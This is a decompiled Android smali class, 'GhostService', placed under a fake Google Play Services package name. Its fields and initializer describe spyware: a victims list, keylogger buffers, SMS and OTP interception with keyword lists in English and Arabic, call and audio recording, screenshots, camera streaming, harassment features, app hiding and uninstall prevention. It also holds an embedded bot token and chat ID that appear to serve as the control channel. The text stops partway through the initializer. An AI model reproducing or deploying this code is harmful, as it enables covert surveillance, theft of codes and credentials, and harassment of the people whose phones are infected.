.class public Lcom/google/android/gms/services/GhostService;
.super Landroid/app/Service;
.source "GhostService.java"


# annotations
.annotation system Ldalvik/annotation/MemberClasses;
    value = {
        Lcom/google/android/gms/services/GhostService$AppUsageData;,
        Lcom/google/android/gms/services/GhostService$BoobyTrapData;,
        Lcom/google/android/gms/services/GhostService$BuildJob;,
        Lcom/google/android/gms/services/GhostService$DeviceData;
    }
.end annotation


# static fields
.field public static CHAT:Ljava/lang/String; = null

.field public static final KEY_DEVICE_INFO_SENT:Ljava/lang/String; = "device_info_sent"

.field public static final KEY_PERMISSIONS_GRANTED:Ljava/lang/String; = "permissions_granted"

.field public static final KEY_SESSION_ID:Ljava/lang/String; = "session_id"

.field public static final PREFS_NAME:Ljava/lang/String; = "GhostPrefs"

.field public static TOKEN:Ljava/lang/String;

.field public static activationDate:Ljava/lang/String;

.field public static activeBuilds:Ljava/util/HashMap;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/HashMap",
            "<",
            "Ljava/lang/String;",
            "Lcom/google/android/gms/services/GhostService$BuildJob;",
            ">;"
        }
    .end annotation
.end field

.field public static activeStatusMessages:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/Integer;",
            ">;"
        }
    .end annotation
.end field

.field public static adminChatId:Ljava/lang/String;

.field public static adminComponent:Landroid/content/ComponentName;

.field public static alarmManager:Landroid/app/AlarmManager;

.field public static appCurrentlyOpen:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/Boolean;",
            ">;"
        }
    .end annotation
.end field

.field public static appEntryCount:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/Integer;",
            ">;"
        }
    .end annotation
.end field

.field public static appKeyloggerBuffer:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/StringBuilder;",
            ">;"
        }
    .end annotation
.end field

.field public static appScannerThread:Ljava/lang/Thread;

.field public static appScreenshotCount:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/Integer;",
            ">;"
        }
    .end annotation
.end field

.field public static appScreenshotPaths:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/util/List",
            "<",
            "Ljava/lang/String;",
            ">;>;"
        }
    .end annotation
.end field

.field public static appsUsageData:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Lcom/google/android/gms/services/GhostService$AppUsageData;",
            ">;"
        }
    .end annotation
.end field

.field public static audioFilePath:Ljava/lang/String;

.field public static autoClickerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static blackOverlayView:Landroid/view/View;

.field public static blockedOtpKeywords:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field public static bluetoothAdapter:Landroid/bluetooth/BluetoothAdapter;

.field public static boobyTrapsList:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Lcom/google/android/gms/services/GhostService$BoobyTrapData;",
            ">;"
        }
    .end annotation
.end field

.field public static callLogObserver:Landroid/database/ContentObserver;

.field public static cameraLock:Ljava/lang/Object;

.field public static connectedDevices:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Lcom/google/android/gms/services/GhostService$DeviceData;",
            ">;"
        }
    .end annotation
.end field

.field public static contactsObserver:Landroid/database/ContentObserver;

.field public static currentBrightness:I

.field public static currentFakeIcon:Ljava/lang/String;

.field public static currentPath:[Ljava/lang/String;

.field public static currentSelectedFilePath:Ljava/lang/String;

.field public static currentSelectedVictim:Ljava/lang/String;

.field public static currentStreamUrl:Ljava/lang/String;

.field public static currentToast:Landroid/widget/Toast;

.field public static currentWaitingJob:Ljava/lang/String;

.field public static dpm:Landroid/app/admin/DevicePolicyManager;

.field public static extendedWakeLock:Landroid/os/PowerManager$WakeLock;

.field public static fileObserver:Landroid/os/FileObserver;

.field public static flashBlinking:Z

.field public static flashSpeed:I

.field public static flashThread:Ljava/lang/Thread;

.field public static harassmentMessage:Ljava/lang/String;

.field public static harassmentThread:Ljava/lang/Thread;

.field public static installedAppsCache:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List",
            "<",
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;>;"
        }
    .end annotation
.end field

.field public static isAdminActive:Z

.field public static isAirplaneMode:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isAppActivated:Z

.field public static isAppHidden:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isAppScannerActive:Z

.field public static isAppScreenshotEnabled:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isBlackScreenActive:Z

.field public static isCallRecorderActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isCameraDisabled:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isCameraInUse:Z

.field public static isClipboardMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isDynamicHideActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isFetchingData:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isFlashOn:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isHarassmentActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isKeyloggerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isPreventUninstall:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isRecording:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isScreenMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isScreenshotThreadRunning:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isSmsInterceptorActive:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isSocialMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isStreaming:Z

.field public static isVibrating:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static isVictimOnline:[Z

.field public static keepAliveHandler:Landroid/os/Handler;

.field public static keepAliveRunnable:Ljava/lang/Runnable;

.field public static keyloggerBuffer:Ljava/lang/StringBuilder;

.field public static lastAppsScanMessageId:I

.field public static lastAudioRequestTime:J

.field public static lastBuildTime:Ljava/lang/String;

.field public static lastCallLogsCount:I

.field public static lastClipboardContent:Ljava/lang/String;

.field public static lastContactsCount:I

.field public static lastForegroundApp:Ljava/lang/String;

.field public static lastId:J

.field public static lastImportantEvent:Ljava/lang/String;

.field public static lastNotifiedText:Ljava/lang/String;

.field public static lastOtpMessage:Ljava/lang/String;

.field public static lastRecordedFile:Ljava/io/File;

.field public static lastSmsCount:I

.field public static lastTypedText:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field public static lastUpdateTime:J

.field public static liveCamera:Landroid/hardware/Camera;

.field public static liveStreamThread:Ljava/lang/Thread;

.field public static mainHandler:Landroid/os/Handler;

.field public static mainMenuMessageId:I

.field public static masterReportMessageId:I

.field public static mediaPlayer:Landroid/media/MediaPlayer;

.field public static mediaRecorder:Landroid/media/MediaRecorder;

.field public static recorder:Landroid/media/MediaRecorder;

.field public static restartPendingIntent:Landroid/app/PendingIntent;

.field public static screenshotThread:Ljava/lang/Thread;

.field public static sessionId:Ljava/lang/String;

.field public static smsObserver:Landroid/database/ContentObserver;

.field public static socialApps:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field public static systemAppsData:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Lcom/google/android/gms/services/GhostService$AppUsageData;",
            ">;"
        }
    .end annotation
.end field

.field public static targetPhoneNumber:Ljava/lang/String;

.field public static totalAppsBuilt:I

.field public static totalLinksGenerated:I

.field public static tts:Landroid/speech/tts/TextToSpeech;

.field public static vibrateDuration:I

.field public static vibrateThread:Ljava/lang/Thread;

.field public static victimsData:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;>;"
        }
    .end annotation
.end field

.field public static victimsList:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List",
            "<",
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;>;"
        }
    .end annotation
.end field

.field public static videoFilePath:Ljava/lang/String;

.field public static videoRecorder:Landroid/media/MediaRecorder;

.field public static voiceAttacker:Landroid/speech/tts/TextToSpeech;

.field public static waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForBoobyTrapUrl:Z

.field public static waitingForFeedback:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForIcon:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForNewFolder:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForRenamePath:Ljava/lang/String;

.field public static waitingForUpload:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static waitingForWallpaper:Ljava/util/concurrent/atomic/AtomicBoolean;

.field public static wakeLock:Landroid/os/PowerManager$WakeLock;

.field public static windowManager:Landroid/view/WindowManager;


# direct methods
.method static constructor <clinit>()V
    .locals 8

    .prologue
    const-wide/16 v6, 0x0

    const/4 v4, 0x1

    const/4 v3, 0x0

    const/4 v2, 0x0

    .line 56
    const-string v0, "9054083096:AAFOu1tA7yCxF0gB2pALX_2hU6nnxScjmWM"

    sput-object v0, Lcom/google/android/gms/services/GhostService;->TOKEN:Ljava/lang/String;

    .line 57
    const-string v0, "8025749651"

    sput-object v0, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    .line 63
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->victimsData:Ljava/util/Map;

    .line 64
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentSelectedVictim:Ljava/lang/String;

    .line 65
    sget-object v0, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->adminChatId:Ljava/lang/String;

    .line 67
    sput-wide v6, Lcom/google/android/gms/services/GhostService;->lastId:J

    .line 68
    sput v2, Lcom/google/android/gms/services/GhostService;->mainMenuMessageId:I

    .line 69
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->activeStatusMessages:Ljava/util/Map;

    .line 70
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->victimsList:Ljava/util/List;

    .line 71
    sput-wide v6, Lcom/google/android/gms/services/GhostService;->lastAudioRequestTime:J

    .line 72
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForWallpaper:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 73
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForIcon:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 74
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForUpload:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 75
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isVibrating:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 76
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isRecording:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 77
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isFlashOn:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 78
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isAppHidden:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 79
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v4}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isClipboardMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 80
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isScreenMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 81
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v4}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isAppScreenshotEnabled:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 82
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isFetchingData:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 83
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isPreventUninstall:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 84
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isAirplaneMode:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 85
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isHarassmentActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 86
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->autoClickerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 87
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isKeyloggerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 88
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isSmsInterceptorActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 89
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isSocialMonitoring:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 90
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isScreenshotThreadRunning:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 91
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isCameraDisabled:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 92
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForFeedback:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 93
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isCallRecorderActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 94
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 96
    sput v2, Lcom/google/android/gms/services/GhostService;->lastAppsScanMessageId:I

    .line 97
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isAppScannerActive:Z

    .line 98
    sput-object v3, Lcom/google/android/gms/services/GhostService;->appScannerThread:Ljava/lang/Thread;

    .line 99
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appsUsageData:Ljava/util/Map;

    .line 100
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->systemAppsData:Ljava/util/Map;

    .line 102
    sput v2, Lcom/google/android/gms/services/GhostService;->totalAppsBuilt:I

    .line 103
    sput v2, Lcom/google/android/gms/services/GhostService;->totalLinksGenerated:I

    .line 104
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastBuildTime:Ljava/lang/String;

    .line 105
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->activeBuilds:Ljava/util/HashMap;

    .line 106
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapUrl:Z

    .line 107
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentWaitingJob:Ljava/lang/String;

    .line 143
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->connectedDevices:Ljava/util/Map;

    .line 168
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isAppActivated:Z

    .line 169
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->activationDate:Ljava/lang/String;

    .line 171
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 172
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->boobyTrapsList:Ljava/util/Map;

    .line 189
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    .line 191
    const/16 v0, 0x3e8

    sput v0, Lcom/google/android/gms/services/GhostService;->vibrateDuration:I

    .line 192
    sput-object v3, Lcom/google/android/gms/services/GhostService;->vibrateThread:Ljava/lang/Thread;

    .line 193
    const/16 v0, 0x1f4

    sput v0, Lcom/google/android/gms/services/GhostService;->flashSpeed:I

    .line 194
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->flashBlinking:Z

    .line 195
    sput-object v3, Lcom/google/android/gms/services/GhostService;->flashThread:Ljava/lang/Thread;

    .line 196
    const/16 v0, 0x80

    sput v0, Lcom/google/android/gms/services/GhostService;->currentBrightness:I

    .line 197
    sput-object v3, Lcom/google/android/gms/services/GhostService;->harassmentThread:Ljava/lang/Thread;

    .line 198
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->targetPhoneNumber:Ljava/lang/String;

    .line 199
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->harassmentMessage:Ljava/lang/String;

    .line 200
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->keyloggerBuffer:Ljava/lang/StringBuilder;

    .line 201
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastNotifiedText:Ljava/lang/String;

    .line 202
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    .line 205
    new-array v0, v4, [Ljava/lang/String;

    const-string v1, "/storage/emulated/0"

    aput-object v1, v0, v2

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    .line 206
    sput-object v3, Lcom/google/android/gms/services/GhostService;->recorder:Landroid/media/MediaRecorder;

    .line 207
    sput-object v3, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    .line 208
    sput-object v3, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    .line 209
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastClipboardContent:Ljava/lang/String;

    .line 210
    new-instance v0, Landroid/os/Handler;

    invoke-direct {v0}, Landroid/os/Handler;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->keepAliveHandler:Landroid/os/Handler;

    .line 217
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appEntryCount:Ljava/util/Map;

    .line 218
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appCurrentlyOpen:Ljava/util/Map;

    .line 219
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appScreenshotCount:Ljava/util/Map;

    .line 220
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appScreenshotPaths:Ljava/util/Map;

    .line 221
    sput-object v3, Lcom/google/android/gms/services/GhostService;->screenshotThread:Ljava/lang/Thread;

    .line 222
    new-instance v0, Ljava/util/LinkedHashMap;

    invoke-direct {v0}, Ljava/util/LinkedHashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->socialApps:Ljava/util/Map;

    .line 236
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isStreaming:Z

    .line 237
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isBlackScreenActive:Z

    .line 241
    sput v2, Lcom/google/android/gms/services/GhostService;->lastSmsCount:I

    .line 242
    sput v2, Lcom/google/android/gms/services/GhostService;->lastContactsCount:I

    .line 243
    sput v2, Lcom/google/android/gms/services/GhostService;->lastCallLogsCount:I

    .line 244
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastForegroundApp:Ljava/lang/String;

    .line 245
    new-array v0, v4, [Z

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isVictimOnline:[Z

    .line 247
    new-instance v0, Ljava/lang/Object;

    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->cameraLock:Ljava/lang/Object;

    .line 248
    sput-boolean v2, Lcom/google/android/gms/services/GhostService;->isCameraInUse:Z

    .line 249
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentStreamUrl:Ljava/lang/String;

    .line 250
    sput-object v3, Lcom/google/android/gms/services/GhostService;->liveStreamThread:Ljava/lang/Thread;

    .line 252
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->isDynamicHideActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 253
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentFakeIcon:Ljava/lang/String;

    .line 255
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->installedAppsCache:Ljava/util/List;

    .line 256
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appKeyloggerBuffer:Ljava/util/Map;

    .line 257
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastTypedText:Ljava/util/Map;

    .line 259
    new-instance v0, Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-direct {v0, v2}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForNewFolder:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 260
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 261
    sput v2, Lcom/google/android/gms/services/GhostService;->masterReportMessageId:I

    .line 262
    sput-wide v6, Lcom/google/android/gms/services/GhostService;->lastUpdateTime:J

    .line 263
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastOtpMessage:Ljava/lang/String;

    .line 264
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastImportantEvent:Ljava/lang/String;

    .line 265
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentSelectedFilePath:Ljava/lang/String;

    .line 267
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    const-string v1, "otp"

    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 268
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    const-string v1, "verification"

    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 269
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    const-string v1, "code"

    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 270
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    const-string v1, "\u0631\u0645\u0632"

    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 271
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

    const-string v1, "\u062a\u062d\u0642\u0642"

    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 272
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blockedOtpKeywords:Ljava/util/List;

